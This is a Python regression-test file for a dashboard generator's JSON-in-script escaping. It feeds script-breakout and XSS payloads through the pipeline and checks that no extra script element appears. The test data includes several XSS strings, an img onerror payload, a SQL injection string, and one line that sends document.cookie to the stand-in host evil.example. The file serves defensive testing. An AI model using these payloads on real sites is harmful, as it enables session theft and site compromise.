"""Tests for `backend.local.html_generator` — SECURITY FIX regression
tests (code review follow-up) for `safe_json_embed`, the mechanism that
prevents a malicious cell value from breaking out of the
`<script type="application/json">` tag its data is embedded in.

This is a different vector from the `escapeHtml()`/`innerHTML` XSS
protection tested extensively on the frontend side
(`frontend/tests/escapeHtml.test.js` and friends) — that protects
values *rendered into the visible DOM*; this protects values at the
point they're written into the page's raw HTML source in the first
place, before any JavaScript ever runs.
"""

from __future__ import annotations

import datetime as dt
import html.parser
import json
import unittest

from backend.local.html_generator import generate_html, json_default, safe_json_embed
from backend.api.pipeline import build_dashboard_payload, process_upload_bytes
from backend.tests.fixtures.xlsx_builder import build_xlsx

_HEADERS = [
    "ID", "No", "Client ID", "Дата продажи", "Дата начала", "Дата окончания",
    "Обуч-ся", "Тренер", "Напр-ие", "Ответств-й",
]
_TODAY = dt.date(2024, 3, 15)


class _ScriptElementCounter(html.parser.HTMLParser):
    """Counts `<script>` elements the way a real browser's HTML parser
    would see them — not a substring search. This is the rigorous way
    to confirm an injection attempt didn't create an extra, attacker-
    controlled script element: count them with an actual HTML parser,
    not `"<script" in html_text`.
    """

    def __init__(self) -> None:
        super().__init__()
        self.script_tag_count = 0

    def handle_starttag(self, tag: str, attrs: list) -> None:
        if tag == "script":
            self.script_tag_count += 1


def count_script_elements(html_content: str) -> int:
    parser = _ScriptElementCounter()
    parser.feed(html_content)
    return parser.script_tag_count


def extract_dashboard_data_json(html_content: str) -> dict:
    """Pulls out the `<script type="application/json" id="dashboard-data">`
    element's actual text content and JSON-decodes it — simulating
    exactly what the browser's `JSON.parse(el.textContent)` does.
    """
    marker_start = html_content.index('id="dashboard-data">') + len('id="dashboard-data">')
    marker_end = html_content.index("</script>", marker_start)
    raw_json_text = html_content[marker_start:marker_end]
    return json.loads(raw_json_text)


class SafeJsonEmbedTest(unittest.TestCase):
    """Direct unit tests of `safe_json_embed` — no HTML generation
    involved, just the escaping function itself.
    """

    def test_closing_script_tag_is_escaped(self) -> None:
        result = safe_json_embed({"value": "</script>"})

        self.assertNotIn("</script>", result)
        self.assertIn('<\\/script>', result)

    def test_full_script_tag_pair_is_neutralized(self) -> None:
        payload = "<script>alert(document.cookie)</script>"

        result = safe_json_embed({"value": payload})

        # The dangerous part is specifically the closing tag — a
        # browser's HTML parser can't start a *nested* script element
        # from a bare opening `<script>` while already inside one, so
        # only `</` sequences are actually replaced; verify both that
        # the closing tag is neutralized and that the value still
        # round-trips to the exact original string (see the round-trip
        # test below for the full check).
        self.assertNotIn("</script>", result)
        self.assertIn("<script>alert(document.cookie)", result)

    def test_multiple_occurrences_are_all_escaped(self) -> None:
        payload = "</script><script>evil()</script><script>evil2()</script>"

        result = safe_json_embed({"value": payload})

        self.assertNotIn("</script>", result)
        self.assertEqual(result.count("<\\/script>"), 3)

    def test_closing_style_tag_is_also_escaped(self) -> None:
        # </ is escaped generically, not just </script — a closing
        # </style> (or any other closing tag) sitting inside a
        # surrounding <style> block would be just as dangerous.
        result = safe_json_embed({"value": "</style><style>body{display:none}</style>"})

        self.assertNotIn("</style>", result)

    def test_quotes_and_backslashes_round_trip_correctly(self) -> None:
        payload = 'He said "hello" and used a \\backslash\\ and a \'quote\''

        embedded = safe_json_embed({"value": payload})
        decoded = json.loads(embedded)

        self.assertEqual(decoded["value"], payload)

    def test_html_comment_boundaries_do_not_break_anything(self) -> None:
        payload = "<!-- comment --> and --> and <!--"

        embedded = safe_json_embed({"value": payload})
        decoded = json.loads(embedded)

        self.assertEqual(decoded["value"], payload)

    def test_unicode_line_separators_round_trip_correctly(self) -> None:
        # U+2028/U+2029 are valid JSON string characters but historically
        # break raw JS string literals if embedded unescaped as a JS
        # expression. Not a risk here (the payload is parsed via
        # JSON.parse from a script's textContent, not evaluated as a JS
        # literal) but must still round-trip correctly regardless.
        payload = "line one\u2028line two\u2029line three"

        embedded = safe_json_embed({"value": payload})
        decoded = json.loads(embedded)

        self.assertEqual(decoded["value"], payload)

    def test_ampersand_and_angle_brackets_round_trip_correctly(self) -> None:
        payload = "Tom & Jerry <not a real tag> end"

        embedded = safe_json_embed({"value": payload})
        decoded = json.loads(embedded)

        self.assertEqual(decoded["value"], payload)

    def test_a_lone_closing_angle_bracket_after_slash_is_not_double_escaped(self) -> None:
        # Sanity check on the replacement itself: "</" must become
        # "<\/" exactly once per occurrence, not mangle adjacent text.
        result = safe_json_embed({"value": "a</b</c"})

        decoded = json.loads(result)
        self.assertEqual(decoded["value"], "a</b</c")

    def test_dates_are_serialized_via_isoformat(self) -> None:
        embedded = safe_json_embed({"when": dt.date(2024, 3, 15)})
        decoded = json.loads(embedded)

        self.assertEqual(decoded["when"], "2024-03-15")

    def test_non_serializable_object_raises_type_error(self) -> None:
        with self.assertRaises(TypeError):
            safe_json_embed({"bad": object()})

    def test_round_trip_preserves_the_exact_original_value_for_a_battery_of_payloads(self) -> None:
        # The single most important property: whatever safe_json_embed
        # does to the raw JSON text, JSON.parse (simulated here via
        # json.loads, which applies the identical \/ -> / unescaping
        # rule the JSON spec defines) must always reconstruct the
        # EXACT original string — the escaping must be invisible to
        # legitimate consumers, only defeating the HTML parser.
        malicious_payloads = [
            "</script>",
            "<script>alert(1)</script>",
            "</SCRIPT>",  # case variation
            "</script ><script>alert(1)</script>",  # with a space
            "\"; alert(1); //",
            "\\</script>",
            "</script></script></script>",
            "<img src=x onerror=alert(1)>",
            "'; DROP TABLE members; --",
        ]
        for payload in malicious_payloads:
            with self.subTest(payload=payload):
                embedded = safe_json_embed({"student_name": payload})
                decoded = json.loads(embedded)
                self.assertEqual(decoded["student_name"], payload)


class GenerateHtmlScriptBreakoutTest(unittest.TestCase):
    """Integration-level tests through `generate_html` itself — the
    actual HTML-generation boundary, not just the escaping function in
    isolation.
    """

    def _generate(self, malicious_value: str) -> str:
        rows = [
            {
                "id": 1,
                "client_id": "C1",
                "student_name": malicious_value,
                "discipline": "Yoga",
                "coach": "Coach1",
                "manager": "Mgr1",
                "status": "overdue_1mo",
                "end_date": dt.datetime(2024, 1, 31),
                "days_overdue": 44,
                "cancelled": False,
            }
        ]
        cleaning_report_dict = {"skipped_missing_fields": 0, "skipped_duplicates": 0, "total_input": 1, "total_output": 1}
        initial_payload = {
            "kpis": {}, "trends": {}, "breakdowns": {}, "at_risk": [], "delta": {}, "cleaning_report": cleaning_report_dict,
        }
        return generate_html(
            rows, None, cleaning_report_dict, initial_payload, _TODAY, "sample.xlsx", dt.datetime(2024, 3, 15, 10, 0, 0)
        )

    def test_a_script_breakout_payload_never_creates_an_extra_script_element(self) -> None:
        malicious_value = "</script><script>window.location='https://evil.example/steal?c='+document.cookie</script>"

        html_content = self._generate(malicious_value)

        # A real HTML parser must see EXACTLY two <script> elements —
        # the JSON data tag and the bundled-JS tag — never a third,
        # attacker-injected one, regardless of what's inside the data.
        self.assertEqual(count_script_elements(html_content), 2)

    def test_the_malicious_value_survives_intact_inside_the_json_data(self) -> None:
        malicious_value = "</script><script>alert(document.cookie)</script>"

        html_content = self._generate(malicious_value)
        embedded_data = extract_dashboard_data_json(html_content)

        self.assertEqual(embedded_data["rows"][0]["student_name"], malicious_value)

    def test_various_breakout_attempts_all_fail_to_add_a_script_element(self) -> None:
        payloads = [
            "</script><script>alert(1)</script>",
            "</SCRIPT><script>alert(1)</script>",
            "</script ><script>alert(1)</script>",
            "\"></script><script>alert(1)</script>",
            "<script>alert(1)</script>",
            "</style></script><script>alert(1)</script>",
        ]
        for payload in payloads:
            with self.subTest(payload=payload):
                html_content = self._generate(payload)
                self.assertEqual(count_script_elements(html_content), 2)

    def test_quotes_and_backslashes_in_the_input_do_not_break_html_generation(self) -> None:
        malicious_value = 'Name with "quotes" and \\backslashes\\ and \'apostrophes\''

        html_content = self._generate(malicious_value)  # must not raise
        embedded_data = extract_dashboard_data_json(html_content)

        self.assertEqual(embedded_data["rows"][0]["student_name"], malicious_value)
        self.assertEqual(count_script_elements(html_content), 2)


class GenerateDashboardScriptBreakoutTest(unittest.TestCase):
    """The same protection, exercised through the full real pipeline —
    `process_upload_bytes` -> `build_dashboard_payload` -> `generate_html` —
    exactly as `backend/local/run.py`'s `generate_dashboard` composes
    them, so this is verified at the boundary a real malicious upload
    would actually cross.
    """

    def test_a_malicious_student_name_in_a_real_uploaded_file_cannot_break_out_of_the_script_tag(self) -> None:
        malicious_name = "</script><script>alert(document.cookie)</script>"
        rows_in = [
            [1, 100, "C1", dt.date(2024, 1, 1), dt.date(2024, 1, 1), dt.date(2024, 1, 31),
             malicious_name, "Coach1", "Yoga", "Mgr1"]
        ]
        xlsx_bytes = build_xlsx([_HEADERS, *rows_in])

        processed_rows, cleaning_report = process_upload_bytes(xlsx_bytes, today=_TODAY)
        initial_payload = build_dashboard_payload(processed_rows, cleaning_report, None, today=_TODAY)
        html_content = generate_html(
            processed_rows, None, cleaning_report, initial_payload, _TODAY, "sample.xlsx", dt.datetime(2024, 3, 15)
        )

        self.assertEqual(count_script_elements(html_content), 2)
        embedded_data = extract_dashboard_data_json(html_content)
        self.assertEqual(embedded_data["rows"][0]["student_name"], malicious_name)
        # And the at-risk row rendered into the initial (Python-computed)
        # payload also carries the value through untouched at this layer
        # — escapeHtml() is what neutralizes it for display, tested
        # separately on the JS side; this layer's job is only to not
        # let it break the surrounding HTML/script structure.
        self.assertEqual(initial_payload["at_risk"][0]["student_name"], malicious_name)

    def test_generate_dashboard_itself_writes_html_where_the_payload_cannot_break_out(self) -> None:
        # The same check one layer up: through backend.local.run's
        # actual generate_dashboard() — full CLI-level orchestration,
        # including the file I/O and storage rotation a real `run.bat`
        # invocation performs, not just the pipeline functions composed
        # directly.
        import tempfile
        from pathlib import Path

        from backend.local.run import generate_dashboard

        malicious_name = "</script><script>alert(document.cookie)</script>"
        rows_in = [
            [1, 100, "C1", dt.date(2024, 1, 1), dt.date(2024, 1, 1), dt.date(2024, 1, 31),
             malicious_name, "Coach1", "Yoga", "Mgr1"]
        ]
        xlsx_bytes = build_xlsx([_HEADERS, *rows_in])

        with tempfile.TemporaryDirectory() as tmp_dir:
            data_dir = Path(tmp_dir)
            input_path = data_dir / "input.xlsx"
            input_path.write_bytes(xlsx_bytes)

            output_path = generate_dashboard(input_path, today=_TODAY, data_dir=data_dir)
            html_content = output_path.read_text(encoding="utf-8")

        self.assertEqual(count_script_elements(html_content), 2)
        embedded_data = extract_dashboard_data_json(html_content)
        self.assertEqual(embedded_data["rows"][0]["student_name"], malicious_name)


if __name__ == "__main__":
    unittest.main()
